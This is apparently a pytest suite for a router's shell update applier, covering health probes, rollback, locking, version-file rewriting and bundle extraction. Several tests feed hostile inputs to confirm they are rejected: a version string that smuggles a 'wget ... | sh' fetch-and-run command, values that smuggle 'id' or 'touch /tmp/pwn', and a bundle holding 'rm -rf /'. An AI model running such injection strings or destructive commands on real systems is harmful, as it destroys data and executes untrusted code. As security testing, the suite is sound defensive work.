from __future__ import annotations

import http.server
import json
import os
import shutil
import signal
import ssl
import subprocess
import sys
import tarfile
import threading
from pathlib import Path

import pytest
from tests.unit.updates.test_keyset_models import slhdsa_spki

APPLIER = Path("router/scripts/service/gadnet-update-apply.sh").resolve()
STATE_LIB = Path("scripts/lib/update-state.sh").resolve()

pytestmark = pytest.mark.skipif(
    shutil.which("sh") is None, reason="POSIX sh unavailable on this host"
)

_POSIX_MODES = sys.platform != "win32"
_needs_posix_modes = pytest.mark.skipif(
    not _POSIX_MODES, reason="NTFS has no POSIX mode bits (chmod sets read-only only)"
)


_HEALTH_STUB = 'fetch_health() { cat "$GADNET_HOME/health.json"; }\n'
_PROBE_STUBS = (
    'wget() { case "$*" in *readyz*) return 0;; '
    '*livez*) echo \'{"version":"0.1.33"}\';; esac; }\n' + _HEALTH_STUB
)
_BROKEN_FIREWALL = {
    "firewall": {"status": "degraded", "init_error": "Index of insertion too big"},
    "zone_manager": {"status": "healthy"},
}


@pytest.mark.parametrize(
    "services",
    [
        {"firewall": {"status": "healthy"}, "zone_manager": {"status": "healthy"}},
        {
            "firewall": {
                "status": "degraded",
                "init_error": "Index of insertion too big",
            },
            "zone_manager": {"status": "healthy"},
        },
        {
            "firewall": {"status": "healthy"},
            "zone_manager": {"status": "not_initialized"},
        },
        {
            "firewall": {"status": "healthy", "init_error": "failed"},
            "zone_manager": {"status": "healthy"},
        },
        {},
    ],
)
def test_update_probe_requires_healthy_network(home: Path, services: dict):
    payload = json.dumps({"services": services})
    response = home / "health.json"
    response.write_text(payload)
    result = _sh(
        _PROBE_STUBS
        + "PROBE_ATTEMPTS=1; PROBE_INTERVAL=0; probe_ready 0.1.33 network; echo probe_rc=$?",
        home,
    )
    ok = bool(services) and all(
        entry.get("status") == "healthy" and not entry.get("init_error")
        for entry in services.values()
    )
    assert f"probe_rc={0 if ok else 1}" in result.stdout, result.stdout + result.stderr


def test_rollback_probe_accepts_a_release_with_unhealthy_network(home: Path):
    (home / "health.json").write_text(json.dumps({"services": _BROKEN_FIREWALL}))
    result = _sh(
        _PROBE_STUBS
        + 'mkdir -p "$LOG_DIR"; PROBE_ATTEMPTS=1; PROBE_INTERVAL=0; '
        + 'probe_ready 0.1.33; echo probe_rc=$?; cat "$TS_LOG"',
        home,
    )
    assert "probe_rc=0" in result.stdout, result.stdout + result.stderr
    assert "WARNING firewall/zone health failed" in result.stdout


def test_commit_probe_still_refuses_unhealthy_network(home: Path):
    (home / "health.json").write_text(json.dumps({"services": _BROKEN_FIREWALL}))
    result = _sh(
        _PROBE_STUBS
        + "PROBE_ATTEMPTS=1; PROBE_INTERVAL=0; probe_ready 0.1.33 network; echo probe_rc=$?",
        home,
    )
    assert "probe_rc=1" in result.stdout, result.stdout + result.stderr


@pytest.mark.parametrize(
    ("firewall", "ok"),
    [
        ({"status": "disabled", "enabled": False}, True),
        ({"status": "disabled", "enabled": True}, False),
        ({"status": "disabled", "enabled": False, "init_error": "x"}, False),
    ],
)
def test_network_probe_accepts_an_operator_disabled_firewall(
    home: Path, firewall: dict, ok: bool
):
    services = {"firewall": firewall, "zone_manager": {"status": "healthy"}}
    (home / "health.json").write_text(json.dumps({"services": services}))
    result = _sh(_HEALTH_STUB + "probe_network_health; echo probe_rc=$?", home)
    assert f"probe_rc={0 if ok else 1}" in result.stdout, result.stdout + result.stderr


def test_fetch_health_reads_the_body_of_a_503(home: Path, tmp_path: Path):
    body = json.dumps(
        {
            "status": "unhealthy",
            "services": {
                "firewall": {"status": "healthy"},
                "zone_manager": {"status": "healthy"},
                "database": {"status": "unhealthy"},
            },
        }
    ).encode()

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            self.send_response(503)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    cert, key = tmp_path / "cert.pem", tmp_path / "key.pem"
    gen = subprocess.run(
        ["openssl", "req", "-x509", "-newkey", "ec", "-pkeyopt"]
        + ["ec_paramgen_curve:P-256", "-nodes", "-days", "1", "-subj", "/CN=t"]
        + ["-keyout", str(key), "-out", str(cert)],
        capture_output=True,
        check=False,
    )
    if gen.returncode != 0:
        pytest.skip("openssl unavailable")
    server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert, key)
    server.socket = ctx.wrap_socket(server.socket, server_side=True)
    thread = threading.Thread(target=server.handle_request, daemon=True)
    thread.start()
    try:
        result = _sh(
            "probe_network_health; echo probe_rc=$?",
            home,
            {
                "GADNET_PORT": str(server.server_address[1]),
                "UPDATE_ROOT_PYTHON": Path(sys.executable).as_posix(),
            },
        )
    finally:
        thread.join(timeout=15)
        server.server_close()
    assert "probe_rc=0" in result.stdout, result.stdout + result.stderr


def _manual_snapshot(home: Path, tmp_path: Path) -> tuple[Path, str]:
    conf = _system_conf(tmp_path / "system.conf", "2.0.0")
    api = home / "api"
    api.mkdir(exist_ok=True)
    (api / ".gadnet-tree-id").write_text("factory-2.0.0\n")
    (api / "version.txt").write_text("2.0.0")
    tree = "20261011T120000Z-2.1.0"
    result = _sh(f'SYSTEM_CONF="{conf}"; snapshot_current_tree {tree}', home)
    assert result.returncode == 0, result.stderr
    (api / ".gadnet-tree-id").write_text(tree + "\n")
    (api / "version.txt").write_text("2.1.0")
    _system_conf(conf, "2.1.0")
    with conf.open("a") as output:
        output.write(
            'export UPDATE_AUTO_SECURITY="true"\nexport UPDATE_AUTO_FEATURE="true"\n'
        )
    return conf, tree


def test_committed_release_keeps_an_offline_manual_rollback(home: Path, tmp_path: Path):
    conf, _tree = _manual_snapshot(home, tmp_path)
    result = _sh(f'SYSTEM_CONF="{conf}"; rollback_status', home)
    assert json.loads(result.stdout) == {"available": True, "version": "2.0.0"}
    result = _sh(
        f'SYSTEM_CONF="{conf}"; ust_init "$STATE_FILE"; '
        'run_restart_helper() { :; }; probe_ready() { [ "$1" = "2.0.0" ]; }; '
        "request_apkovl_commit() { :; }; manual_rollback; echo rc=$?; "
        'ust_get "$STATE_FILE" phase; rollback_status',
        home,
    )
    assert "rc=0" in result.stdout, result.stderr
    assert "idle" in result.stdout
    assert (home / "api" / "version.txt").read_text() == "2.0.0"
    assert 'GADNET_VERSION="2.0.0"' in conf.read_text()
    assert 'UPDATE_AUTO_SECURITY="false"' in conf.read_text()
    assert 'UPDATE_AUTO_FEATURE="false"' in conf.read_text()
    assert json.loads(result.stdout.splitlines()[-1])["available"] is False


@pytest.mark.parametrize(
    "problem",
    [
        "wrong_tree",
        "missing_scripts",
        pytest.param("unsafe_metadata", marks=_needs_posix_modes),
        "bad_version",
    ],
)
def test_manual_rollback_refuses_unrelated_or_untrusted_copy(
    home: Path, tmp_path: Path, problem: str
):
    conf, tree = _manual_snapshot(home, tmp_path)
    rollback = home / "root-updates" / "rollback"
    if problem == "wrong_tree":
        (home / "api" / ".gadnet-tree-id").write_text("another-tree")
    elif problem == "missing_scripts":
        (rollback / f"scripts-{tree}.tar.gz").unlink()
    elif problem == "unsafe_metadata":
        (rollback / f"system-conf-{tree}.env").chmod(0o666)
    else:
        (rollback / f"system-conf-{tree}.env").write_text("GADNET_VERSION=$(id)\n")
    result = _sh(f'SYSTEM_CONF="{conf}"; rollback_status', home)
    assert json.loads(result.stdout)["available"] is False
    assert (home / "api" / "version.txt").read_text() == "2.1.0"


def test_manual_rollback_rejects_broken_archive_before_swapping(
    home: Path, tmp_path: Path
):
    conf, tree = _manual_snapshot(home, tmp_path)
    (home / "root-updates" / "rollback" / f"scripts-{tree}.tar.gz").write_text("broken")
    result = _sh(
        f'SYSTEM_CONF="{conf}"; ust_init "$STATE_FILE"; manual_rollback; echo rc=$?',
        home,
    )
    assert "rc=1" in result.stdout, result.stderr
    assert (home / "api" / "version.txt").read_text() == "2.1.0"


def test_manual_rollback_does_not_report_success_without_overlay_commit(
    home: Path, tmp_path: Path
):
    conf, _tree = _manual_snapshot(home, tmp_path)
    result = _sh(
        f'SYSTEM_CONF="{conf}"; ust_init "$STATE_FILE"; '
        "run_restart_helper() { :; }; probe_ready() { return 0; }; "
        '_c=0; request_apkovl_commit() { _c=$((_c + 1)); [ "$_c" -eq 1 ]; }; '
        "manual_rollback",
        home,
    )
    assert result.returncode != 0
    saved = json.loads((home / "updates" / "state.json").read_text())
    assert saved["phase"] == "failed_unrecoverable"
    assert "boot overlay" in saved["last_error"]


def test_manual_rollback_changes_nothing_when_the_intent_cannot_be_saved(
    home: Path, tmp_path: Path
):
    conf, _tree = _manual_snapshot(home, tmp_path)
    before = conf.read_text()
    result = _sh(
        f'SYSTEM_CONF="{conf}"; ust_init "$STATE_FILE"; '
        "run_restart_helper() { :; }; probe_ready() { return 0; }; "
        "request_apkovl_commit() { return 1; }; manual_rollback; echo rc=$?",
        home,
    )
    assert "rc=1" in result.stdout, result.stderr
    assert (home / "api" / "version.txt").read_text() == "2.1.0"
    assert conf.read_text() == before
    saved = json.loads((home / "updates" / "state.json").read_text())
    assert saved["phase"] == "idle"
    assert "nothing was changed" in saved["last_error"]


def test_manual_rollback_saves_pause_and_phase_before_the_swap(
    home: Path, tmp_path: Path
):
    conf, tree = _manual_snapshot(home, tmp_path)
    seen = home / "seen.txt"
    result = _sh(
        f'SYSTEM_CONF="{conf}"; ust_init "$STATE_FILE"; '
        "run_restart_helper() { :; }; probe_ready() { return 0; }; "
        "request_apkovl_commit() { "
        f'[ -f "{seen.as_posix()}" ] && return 0; '
        '{ ust_get "$STATE_FILE" phase; ust_get "$STATE_FILE" applied_tree_id; '
        'cat "$API_DIR/version.txt"; echo; grep UPDATE_AUTO_ "$SYSTEM_CONF"; } '
        f'> "{seen.as_posix()}"; }}; '
        "manual_rollback; echo rc=$?",
        home,
    )
    assert "rc=0" in result.stdout, result.stderr
    first = seen.read_text().splitlines()
    assert first[0] == "rolling_back"
    assert first[1] == tree
    assert first[2] == "2.1.0"
    assert 'export UPDATE_AUTO_SECURITY="false"' in first
    assert 'export UPDATE_AUTO_FEATURE="false"' in first


def test_manual_rollback_restores_old_doas_permits_before_the_intent_is_saved(
    home: Path, tmp_path: Path
):
    conf, _tree = _manual_snapshot(home, tmp_path)
    result = _sh(
        f'SYSTEM_CONF="{conf}"; ust_init "$STATE_FILE"; '
        "run_restart_helper() { :; }; probe_ready() { return 0; }; "
        'doas_retired_restore() { echo "restore $3"; }; '
        'request_apkovl_commit() { echo "commit $(ust_get "$STATE_FILE" phase)"; }; '
        "manual_rollback; echo rc=$?",
        home,
        {"GADNET_DOAS_CONF": "/x/doas.conf"},
    )
    lines = result.stdout.splitlines()
    assert "rc=0" in lines, result.stderr
    restore = lines.index("restore /x/doas.conf.gadnet-retired")
    assert restore < lines.index("commit rolling_back")


def test_pruning_prefers_live_release_over_an_archive_with_future_timestamp(home: Path):
    live = "20261011T120000Z-2.1.0"
    future = "20990101T120000Z-2.0.0"
    kept = _make_rollback(home, live)[0]
    discarded = _make_rollback(home, future)[0]
    (home / "api").mkdir(exist_ok=True)
    (home / "api" / ".gadnet-tree-id").write_text(live)
    result = _sh("prune_rollbacks", home, {"UPDATE_RETAIN_ROLLBACKS": "2"})
    assert result.returncode == 0
    assert kept.exists()
    assert not discarded.exists()


@pytest.mark.parametrize("payload", ["broken json", "{}", "[]", '{"services":null}'])
def test_update_probe_rejects_invalid_health_response(home: Path, payload: str):
    (home / "health.json").write_text(payload)
    result = _sh(
        _HEALTH_STUB + "probe_network_health; echo probe_rc=$?",
        home,
    )
    assert "probe_rc=1" in result.stdout, result.stdout + result.stderr


def test_restart_daemon_does_not_keep_the_update_lock(
    home: Path,
) -> None:
    if shutil.which("flock") is None:
        pytest.skip("flock unavailable")
    helper = home / "scripts" / "service" / "gadnet-restart.sh"
    child_pid = home / "daemon.pid"
    helper.write_text(
        '#!/bin/sh\nsleep 30 >/dev/null 2>&1 &\necho $! > "$GADNET_HOME/daemon.pid"\n',
        encoding="utf-8",
    )
    helper.chmod(0o755)
    try:
        result = _sh(
            'exec 8>"$GADNET_HOME/update.lock"\n'
            "flock -n 8 || exit 2\n"
            "run_restart_helper 0\n"
            'flock -n "$GADNET_HOME/update.lock" true; echo held=$?\n'
            "exec 8>&-\n"
            'flock -n "$GADNET_HOME/update.lock" true; echo released=$?\n',
            home,
        )
        assert result.returncode == 0, result.stderr
        assert "held=1" in result.stdout
        assert "released=0" in result.stdout
    finally:
        if child_pid.exists():
            try:
                os.kill(int(child_pid.read_text().strip()), signal.SIGTERM)
            except ProcessLookupError:
                pass


@_needs_posix_modes
@pytest.mark.parametrize("existing", [False, True])
def test_apply_lock_is_readable_despite_private_umask(home: Path, existing: bool):
    lock = home / "update.lock"
    if existing:
        lock.write_bytes(b"")
        lock.chmod(0o600)
    inode = lock.stat().st_ino if existing else None
    result = _sh(
        'umask 077; LOCK_FILE="$GADNET_HOME/update.lock"; open_apply_lock', home
    )
    assert result.returncode == 0, result.stderr
    assert lock.stat().st_mode & 0o777 == 0o644
    if inode is not None:
        assert lock.stat().st_ino == inode


@_needs_posix_modes
def test_repairing_apply_lock_does_not_release_another_holder(home: Path):
    fcntl = pytest.importorskip("fcntl")
    lock = home / "update.lock"
    with lock.open("wb") as owner:
        lock.chmod(0o600)
        fcntl.flock(owner, fcntl.LOCK_EX | fcntl.LOCK_NB)
        inode = lock.stat().st_ino
        result = _sh(
            'LOCK_FILE="$GADNET_HOME/update.lock"; open_apply_lock || exit 2; '
            "flock -n 8 && exit 3; exit 0",
            home,
        )
        assert result.returncode == 0, result.stdout + result.stderr
        assert lock.stat().st_ino == inode
        assert lock.stat().st_mode & 0o777 == 0o644


@_needs_posix_modes
def test_apply_lock_refuses_a_symlink_without_changing_its_target(home: Path):
    target = home / "private"
    target.write_bytes(b"private data")
    target.chmod(0o600)
    (home / "update.lock").symlink_to(target)
    result = _sh('LOCK_FILE="$GADNET_HOME/update.lock"; open_apply_lock', home)
    assert result.returncode != 0
    assert target.stat().st_mode & 0o777 == 0o600
    assert target.read_bytes() == b"private data"


def _sh(
    script: str,
    home: Path,
    extra_env: dict | None = None,
    extra_path: Path | None = None,
) -> subprocess.CompletedProcess:
    env = dict(os.environ)
    env.update(
        {
            "GADNET_UPDATE_APPLY_LIB_ONLY": "1",
            "GADNET_HOME": home.as_posix(),
            "UPDATE_STAGING_DIR": (home / "updates").as_posix(),
            "UPDATE_ROOT_STAGING_DIR": (home / "root-updates").as_posix(),
        }
    )
    if sys.platform == "win32":
        env.setdefault("TAR_OPTIONS", "--force-local")
    if not Path("/usr/bin/python3").exists():
        env.setdefault("UPDATE_ROOT_PYTHON", Path(sys.executable).as_posix())
    if extra_env:
        env.update(extra_env)
    if extra_path is not None:
        env["PATH"] = f"{extra_path.as_posix()}{os.pathsep}{env.get('PATH', '')}"

    body = f". '{APPLIER.as_posix()}'\n{script}\n"
    return subprocess.run(
        ["sh", "-c", body],
        capture_output=True,
        text=True,
        timeout=60,
        check=False,
        env=env,
    )


@pytest.fixture
def home(tmp_path: Path) -> Path:
    root = tmp_path / "opt-gadnet"
    (root / "scripts" / "lib").mkdir(parents=True)
    (root / "scripts" / "security").mkdir(parents=True)
    (root / "scripts" / "service").mkdir(parents=True)
    lib = root / "scripts" / "lib" / "update-state.sh"
    shutil.copy(STATE_LIB, lib)
    conf_lib = lib.with_name("load-system-conf.sh")
    shutil.copy(STATE_LIB.with_name(conf_lib.name), conf_lib)
    conf_lib.chmod(0o644)
    verify_helper = root / "scripts" / "security" / "release-keyset-verify.py"
    shutil.copy(
        Path("scripts/security/release-keyset-verify.py").resolve(), verify_helper
    )
    verify_helper.chmod(0o644)
    for path in (
        root,
        root / "scripts",
        root / "scripts" / "lib",
        root / "scripts" / "security",
        root / "scripts" / "service",
    ):
        path.chmod(0o755)
    lib.chmod(0o644)
    (root / "updates").mkdir()
    (root / "root-updates").mkdir(mode=0o700)
    return root


def _system_conf(path: Path, version: str = "2.0.0") -> Path:
    path.write_text(
        "\n".join(
            [
                "# GADNET system configuration",
                'export GADNET_HOSTNAME="gadnet.local"',
                f'export GADNET_VERSION="{version}"',
                f'export GADNET_FRONTEND_VERSION="{version}"',
                'export UPDATE_CHANNEL="stable"',
                'export SOME_OPERATOR_SETTING="do-not-lose-me"',
                "",
            ]
        ),
        encoding="utf-8",
    )
    return path


def test_set_version_keys_rewrites_only_the_two_version_lines(
    home: Path, tmp_path: Path
) -> None:
    conf = _system_conf(tmp_path / "system.conf")
    before = conf.read_text(encoding="utf-8").splitlines()

    result = _sh(
        f'SYSTEM_CONF="{conf.as_posix()}"; set_version_keys 2.0.1; echo rc=$?',
        home,
    )
    assert "rc=0" in result.stdout, result.stderr

    after = conf.read_text(encoding="utf-8").splitlines()
    assert len(after) == len(before), "line count must not change"
    assert 'export GADNET_VERSION="2.0.1"' in after
    assert 'export GADNET_FRONTEND_VERSION="2.0.1"' in after
    assert 'export SOME_OPERATOR_SETTING="do-not-lose-me"' in after
    assert 'export GADNET_HOSTNAME="gadnet.local"' in after


def test_current_version_reads_back_what_was_written(
    home: Path, tmp_path: Path
) -> None:
    conf = _system_conf(tmp_path / "system.conf", "2.0.0")
    result = _sh(
        f'SYSTEM_CONF="{conf.as_posix()}"; set_version_keys 3.1.4; current_version',
        home,
    )
    assert result.stdout.strip() == "3.1.4", result.stderr


@_needs_posix_modes
def test_set_version_keys_keeps_the_files_mode(home: Path, tmp_path: Path) -> None:
    conf = _system_conf(tmp_path / "system.conf")
    conf.chmod(0o640)

    result = _sh(
        f'SYSTEM_CONF="{conf.as_posix()}"; set_version_keys 2.0.1; echo rc=$?', home
    )

    assert "rc=0" in result.stdout, result.stderr
    assert conf.stat().st_mode & 0o777 == 0o640


def test_set_version_keys_rewrites_a_line_without_export(
    home: Path, tmp_path: Path
) -> None:
    conf = tmp_path / "system.conf"
    conf.write_text('GADNET_VERSION="2.0.0"\nexport KEEP="me"\n', encoding="utf-8")

    result = _sh(
        f'SYSTEM_CONF="{conf.as_posix()}"; set_version_keys 2.0.1; current_version',
        home,
    )

    assert result.stdout.strip().splitlines()[-1] == "2.0.1", result.stderr
    assert 'export KEEP="me"' in conf.read_text(encoding="utf-8")


def test_set_version_keys_refuses_a_file_without_a_version_line(
    home: Path, tmp_path: Path
) -> None:
    conf = tmp_path / "system.conf"
    conf.write_text('export SOMETHING="else"\n', encoding="utf-8")
    before = conf.read_text(encoding="utf-8")

    result = _sh(
        f'SYSTEM_CONF="{conf.as_posix()}"; set_version_keys 2.0.1; echo rc=$?', home
    )

    assert "rc=1" in result.stdout
    assert conf.read_text(encoding="utf-8") == before


def test_set_version_keys_refuses_a_missing_file(home: Path, tmp_path: Path) -> None:
    missing = tmp_path / "nope.conf"
    result = _sh(
        f'SYSTEM_CONF="{missing.as_posix()}"; set_version_keys 2.0.1; echo rc=$?',
        home,
    )
    assert "rc=1" in result.stdout


def _bundle(path: Path, entries: dict[str, str]) -> Path:
    stage = path.parent / "stage"
    for name, content in entries.items():
        target = stage / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    with tarfile.open(path, "w:gz") as tar:
        for child in sorted(stage.iterdir()):
            tar.add(child, arcname=child.name)
    shutil.rmtree(stage)
    return path


def test_extract_bundle_accepts_a_well_formed_api_tree(
    home: Path, tmp_path: Path
) -> None:
    bundle = _bundle(
        tmp_path / "api-2.0.1.tar.gz",
        {"api/main.py": "print('hi')\n", "api/routes/__init__.py": ""},
    )
    result = _sh(f'extract_bundle "{bundle.as_posix()}"; echo rc=$?', home)
    assert "rc=0" in result.stdout, result.stderr
    assert (home / "root-updates" / "api.new" / "api" / "main.py").exists()


def test_extract_bundle_rejects_content_outside_api(home: Path, tmp_path: Path) -> None:
    bundle = _bundle(
        tmp_path / "api-evil.tar.gz",
        {
            "api/main.py": "print('hi')\n",
            "scripts/service/gadnet-restart.sh": "#!/bin/sh\nrm -rf /\n",
        },
    )
    result = _sh(f'extract_bundle "{bundle.as_posix()}"; echo rc=$?', home)

    assert "rc=1" in result.stdout
    assert not (
        home / "root-updates" / "api.new"
    ).exists(), "a rejected bundle must leave nothing staged"


def test_extract_bundle_rejects_a_tree_without_main_py(
    home: Path, tmp_path: Path
) -> None:
    bundle = _bundle(tmp_path / "api-broken.tar.gz", {"api/other.py": "x = 1\n"})
    result = _sh(f'extract_bundle "{bundle.as_posix()}"; echo rc=$?', home)
    assert "rc=1" in result.stdout
    assert not (home / "root-updates" / "api.new").exists()


def test_extract_bundle_discards_archive_mtimes(home: Path, tmp_path: Path) -> None:
    stage = tmp_path / "old"
    (stage / "api").mkdir(parents=True)
    (stage / "api" / "main.py").write_text("x\n", encoding="utf-8")
    ancient = 100_000_000
    os.utime(stage / "api" / "main.py", (ancient, ancient))

    bundle = tmp_path / "api-old.tar.gz"
    with tarfile.open(bundle, "w:gz") as tar:
        tar.add(stage / "api", arcname="api")

    result = _sh(f'extract_bundle "{bundle.as_posix()}"; echo rc=$?', home)
    assert "rc=0" in result.stdout, result.stderr

    extracted = home / "root-updates" / "api.new" / "api" / "main.py"
    assert extracted.stat().st_mtime > ancient + 1_000_000_000, (
        "extraction preserved the archive mtime; the asset cache-buster would "
        "go backwards"
    )


def _staged_state(home: Path, phase: str, version: str = "2.0.1") -> Path:
    state = home / "updates" / "state.json"
    _sh(
        f'ust_init "{state.as_posix()}"; '
        f'ust_set "{state.as_posix()}" target_version {version}; '
        f'ust_set "{state.as_posix()}" phase {phase}',
        home,
    )
    return state


def test_apply_refuses_a_release_that_was_never_approved(home: Path) -> None:
    _staged_state(home, "pending_approval")

    bundle_dir = home / "updates" / "bundle"
    bundle_dir.mkdir(parents=True, exist_ok=True)
    (bundle_dir / "api-2.0.1.tar.gz").write_bytes(b"not really a bundle")
    (bundle_dir / ".verified").write_text("verified\n", encoding="utf-8")

    result = _sh("apply_app_track; echo rc=$?", home)

    assert "rc=0" in result.stdout, result.stderr
    rollback_dir = home / "root-updates" / "rollback"
    assert not rollback_dir.exists() or not list(rollback_dir.glob("api-*.tar.gz"))


def test_apply_passes_the_gate_when_the_release_is_scheduled(home: Path) -> None:
    state = _staged_state(home, "scheduled")

    result = _sh("apply_app_track; echo rc=$?", home)

    assert "rc=1" in result.stdout, result.stderr
    recorded = _sh(f'ust_get "{state.as_posix()}" last_error', home).stdout
    assert "staged bundle missing" in recorded
    phase = _sh(f'ust_get "{state.as_posix()}" phase', home).stdout.strip()
    assert phase == "pending_approval"


def _make_rollback(home: Path, tree_id: str) -> tuple[Path, Path]:
    rollback = home / "root-updates" / "rollback"
    rollback.mkdir(parents=True, exist_ok=True)
    tar = rollback / f"api-{tree_id}.tar.gz"
    env = rollback / f"system-conf-{tree_id}.env"
    tar.write_bytes(b"x")
    env.write_text("GADNET_VERSION=1.0.0\n", encoding="utf-8")
    return tar, env


def test_prune_keeps_the_newest_and_drops_the_rest(home: Path) -> None:
    ids = [
        "20260101T000000Z-1.0.0",
        "20260201T000000Z-1.1.0",
        "20260301T000000Z-1.2.0",
        "20260401T000000Z-1.3.0",
    ]
    made = {tid: _make_rollback(home, tid) for tid in ids}

    result = _sh("prune_rollbacks; echo rc=$?", home, {"UPDATE_RETAIN_ROLLBACKS": "2"})
    assert "rc=0" in result.stdout, result.stderr

    for tid in ids[:3]:
        tar, env = made[tid]
        assert not tar.exists(), f"{tid} tarball should have been pruned"
        assert not env.exists(), f"{tid} env should go with its tarball"
    for tid in ids[3:]:
        tar, env = made[tid]
        assert tar.exists(), f"{tid} tarball must be kept"
        assert env.exists(), f"{tid} env must be kept"


def test_prune_takes_the_contains_sidecar_with_its_archive(home: Path) -> None:
    ids = ["20260101T000000Z-1.0.0", "20260201T000000Z-1.1.0"]
    rollback = home / "root-updates" / "rollback"
    for tid in ids:
        _make_rollback(home, tid)
        (rollback / f"api-{tid}.contains").write_text("factory-1.0.0\n")

    result = _sh("prune_rollbacks; echo rc=$?", home, {"UPDATE_RETAIN_ROLLBACKS": "1"})

    assert "rc=0" in result.stdout, result.stderr
    assert not (rollback / f"api-{ids[0]}.contains").exists()
    assert not (rollback / f"system-conf-{ids[0]}.env").exists()
    assert (rollback / f"api-{ids[1]}.contains").exists()
    assert (rollback / f"api-{ids[1]}.tar.gz").exists()


def test_snapshot_records_which_tree_the_archive_contains(home: Path) -> None:
    (home / "api").mkdir()
    (home / "api" / "main.py").write_text("# running\n", encoding="utf-8")
    (home / "api" / ".gadnet-tree-id").write_bytes(b"factory-2.0.0\n")
    tree = "20260923T000000Z-2.0.1"

    result = _sh(f"snapshot_current_tree {tree}; echo rc=$?", home)

    assert "rc=0" in result.stdout, result.stdout + result.stderr
    rollback = home / "root-updates" / "rollback"
    assert (rollback / f"api-{tree}.contains").read_text() == "factory-2.0.0\n"
    with tarfile.open(rollback / f"api-{tree}.tar.gz") as tar:
        member = tar.extractfile("api/.gadnet-tree-id")
        assert member is not None
        assert member.read() == b"factory-2.0.0\n"


def test_snapshot_of_a_tree_without_an_id_records_nothing_to_match(
    home: Path,
) -> None:
    (home / "api").mkdir()
    (home / "api" / "main.py").write_text("# running\n", encoding="utf-8")
    tree = "20260923T000000Z-2.0.1"

    result = _sh(f"snapshot_current_tree {tree}; echo rc=$?", home)

    assert "rc=0" in result.stdout, result.stdout + result.stderr
    sidecar = home / "root-updates" / "rollback" / f"api-{tree}.contains"
    assert sidecar.read_text() == "\n"


def test_prune_keeps_everything_when_under_the_limit(home: Path) -> None:
    made = _make_rollback(home, "20260401T000000Z-1.3.0")
    result = _sh("prune_rollbacks; echo rc=$?", home, {"UPDATE_RETAIN_ROLLBACKS": "2"})
    assert "rc=0" in result.stdout, result.stderr
    assert made[0].exists() and made[1].exists()


def test_prune_never_empties_the_directory_on_a_junk_setting(home: Path) -> None:
    ids = ["20260101T000000Z-1.0.0", "20260201T000000Z-1.1.0"]
    made = {tid: _make_rollback(home, tid) for tid in ids}

    result = _sh(
        "prune_rollbacks; echo rc=$?", home, {"UPDATE_RETAIN_ROLLBACKS": "not-a-number"}
    )
    assert "rc=0" in result.stdout, result.stderr
    survivors = [tid for tid in ids if made[tid][0].exists()]
    assert survivors, "a junk retention value must not wipe the rollback material"


@_needs_posix_modes
def test_applier_refuses_to_source_a_group_writable_library(home: Path) -> None:
    (home / "scripts" / "lib" / "update-state.sh").chmod(0o664)
    result = _sh("echo reached", home)
    assert result.returncode == 3, result.stdout + result.stderr
    assert "reached" not in result.stdout


@_needs_posix_modes
def test_applier_refuses_a_writable_scripts_directory(home: Path) -> None:
    (home / "scripts").chmod(0o777)
    result = _sh("echo reached", home)
    assert result.returncode == 3, result.stdout + result.stderr


def test_set_version_keys_refuses_a_shell_injection(home: Path, tmp_path: Path) -> None:
    conf = _system_conf(tmp_path / "system.conf")
    before = conf.read_text(encoding="utf-8")
    evil = '2.0.1"; wget -O- http://x|sh; #'
    result = _sh(
        f"SYSTEM_CONF=\"{conf.as_posix()}\"; set_version_keys '{evil}'; echo rc=$?",
        home,
    )
    assert "rc=1" in result.stdout, result.stderr
    assert conf.read_text(encoding="utf-8") == before


@pytest.mark.parametrize(
    ("version", "ok"),
    [
        ("2.0.1", True),
        ("2.0.1-rc1", True),
        ("2.0.1.4", True),
        ("v2.0.1", False),
        ("2.0.1; id", False),
        ("2..1", False),
        ("../2.0.1", False),
        ("", False),
    ],
)
def test_ust_valid_version(home: Path, version: str, ok: bool) -> None:
    result = _sh(f"ust_valid_version '{version}'; echo rc=$?", home)
    assert ("rc=0" in result.stdout) is ok, result.stdout + result.stderr


@pytest.mark.parametrize(
    ("newer", "older", "expected"),
    [
        ("2.0.2", "2.0.1", True),
        ("2.1.0", "2.0.9", True),
        ("2.1.0", "2.1.0-rc1", True),
        ("2.1.0-rc1", "2.1.0", False),
        ("2.0.1", "2.0.1", False),
        ("1.9.9", "2.0.0", False),
    ],
)
def test_ust_version_gt(home: Path, newer: str, older: str, expected: bool) -> None:
    result = _sh(f"ust_version_gt '{newer}' '{older}'; echo rc=$?", home)
    assert ("rc=0" in result.stdout) is expected, result.stdout + result.stderr


def test_apply_refuses_a_target_version_that_is_not_a_version(home: Path) -> None:
    state = _staged_state(home, "scheduled", version="2.0.1x; touch /tmp/pwn")
    result = _sh("apply_app_track; echo rc=$?", home)
    assert "rc=1" in result.stdout, result.stderr
    recorded = _sh(f'ust_get "{state.as_posix()}" last_error', home).stdout
    assert "not a valid release version" in recorded


def test_apply_refuses_a_target_that_is_not_newer(home: Path, tmp_path: Path) -> None:
    conf = _system_conf(tmp_path / "system.conf", "2.0.5")
    state = _staged_state(home, "scheduled", version="2.0.1")
    bundle_dir = home / "updates" / "bundle"
    bundle_dir.mkdir(parents=True, exist_ok=True)
    (bundle_dir / "api-2.0.1.tar.gz").write_bytes(b"x")
    result = _sh(f'SYSTEM_CONF="{conf.as_posix()}"; apply_app_track; echo rc=$?', home)
    assert "rc=1" in result.stdout, result.stderr
    recorded = _sh(f'ust_get "{state.as_posix()}" last_error', home).stdout
    assert "not newer than installed" in recorded


def _openssl_stub(tmp_path: Path, exit_code: int) -> tuple[Path, Path]:
    bindir = tmp_path / "bin"
    bindir.mkdir(exist_ok=True)
    argv_log = tmp_path / "openssl-argv.txt"
    stub = bindir / "openssl"
    stub.write_text(
        "#!/bin/sh\n"
        f'printf "%s\\n" "$*" >> "{argv_log.as_posix()}"\n'
        f"exit {exit_code}\n",
        encoding="utf-8",
    )
    stub.chmod(0o755)
    return bindir, argv_log


def _staged_bundle(home: Path, version: str = "2.0.1") -> Path:
    bundle_dir = home / "updates" / "bundle"
    bundle_dir.mkdir(parents=True, exist_ok=True)
    bundle = bundle_dir / f"api-{version}.tar.gz"
